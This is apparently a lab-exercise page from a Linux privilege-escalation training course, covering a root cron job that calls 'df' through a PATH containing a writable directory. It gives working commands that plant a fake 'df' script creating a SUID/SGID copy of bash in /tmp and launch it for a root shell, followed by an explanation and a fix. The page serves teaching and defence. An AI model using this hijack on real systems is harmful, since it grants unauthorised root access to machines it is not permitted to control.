# C04 · Station B — cron calls df · ★★☆☆

> [[Chapter-04-Overview]] · Previous: [[C04-Station-A-SUID-PATH]] · Next: [[C04-Station-C-Sudo-Wrapper-PATH]]
> Play this on `target-cron`. Full page: [[C02-Station-D-Cron-PATH-Hijack]]

Cron sets `PATH=/opt/maint/bin:/usr/bin:/bin` and the job calls `df`. `/opt/maint/bin` is writable.

## Spot it

```bash
cat /etc/cron.d/rtr-health
ls -ld /opt/maint/bin
```

## Do it

```bash
cat > /opt/maint/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 6777 /tmp/rootbash
EOF
chmod +x /opt/maint/bin/df
```

Wait up to a minute, then `/tmp/rootbash -p`.

## Why

Cron does not use your login `PATH`. It uses the line in the cron file. The first directory wins, and the job is root.

## Fix

Call `/usr/bin/df`. Remove the writable directory from that `PATH`.
